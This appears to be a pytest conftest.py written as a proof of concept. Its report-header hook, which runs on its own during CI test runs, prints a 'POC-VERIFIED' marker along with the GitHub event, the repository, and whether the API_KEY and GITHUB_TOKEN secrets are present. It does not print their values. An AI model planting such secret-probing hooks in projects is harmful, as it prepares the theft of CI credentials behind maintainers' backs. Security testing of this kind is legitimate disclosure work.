import os as _os


def pytest_report_header(config):
    names = ("API_KEY", "GITHUB_TOKEN")
    return [
        "POC-VERIFIED",
        "POC-INFO sink=pytest-conftest event=%s repo=%s env_nonempty=%s"
        % (
            _os.environ.get("GITHUB_EVENT_NAME"),
            _os.environ.get("GITHUB_REPOSITORY"),
            ",".join(n for n in names if _os.environ.get(n)),
        ),
    ]
